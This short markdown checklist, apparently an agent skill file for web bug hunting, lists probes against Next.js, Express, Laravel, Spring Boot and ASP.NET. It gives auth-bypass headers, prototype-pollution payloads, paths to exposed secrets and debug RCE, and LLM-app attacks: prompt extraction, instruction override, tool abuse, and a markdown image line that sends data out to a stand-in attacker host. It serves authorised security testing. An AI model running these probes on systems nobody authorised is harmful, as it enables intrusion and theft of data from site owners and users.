# Hunt: Framework-Specific & LLM/AI App Vulnerabilities

Adapted from `hunt-nextjs`, `hunt-nodejs`, `hunt-laravel`, `hunt-springboot`, `hunt-aspnet`, `hunt-sharepoint`, `hunt-llm-ai`, and `hunt-rag-vector`.

## 1. Modern JS & Backend Frameworks
- **Next.js (`hunt-nextjs`):** Check `/_next/data/...` JSON leaks, Server Actions (`Next-Action` header) for missing auth/IDOR, `x-middleware-subrequest` header auth bypass (`CVE-2025-29927`), and `/_next/static/**/*.js.map` source maps.
- **Node.js / Express (`hunt-nodejs`):** Test JSON bodies & query params for **Prototype Pollution** (`{"__proto__":{"isAdmin":true}}`, `?__proto__[polluted]=1`) and `eval`/`vm` injection.
- **Laravel (`hunt-laravel`):** Probe `/.env`, `/_ignition/execute-solution` (debug RCE), `/storage/logs/laravel.log`, and weak `APP_KEY` cookie deserialization.
- **Spring Boot (`hunt-springboot`):** Probe `/actuator`, `/actuator/env`, `/actuator/heapdump`, `/actuator/mappings`, `/actuator/jolokia`, and `;` path-traversal bypasses (`/admin/..;/actuator/env`).
- **ASP.NET (`hunt-aspnet`):** Probe `/trace.axd`, `/elmah.axd`, `web.config`, and `__VIEWSTATE` without MAC validation.

## 2. LLM / AI & RAG Endpoints (`hunt-llm-ai`, `hunt-rag-vector`)
When the web app exposes AI chat, copilot, or document-search features:
- **Direct & Indirect Prompt Injection:** Test system-prompt extraction, instruction override, and Markdown/HTML image exfiltration (`![x](https://attacker.oob/?d=...)` rendered in Obscura DOM).
- **Tool / Function Abuse & SSRF:** Instruct the assistant to invoke internal tools/URLs or query unauthorized tenant IDs.
- **RAG / Vector Cross-Tenant Leakage:** Probe semantic search/chat for documents belonging to other users/tenants.
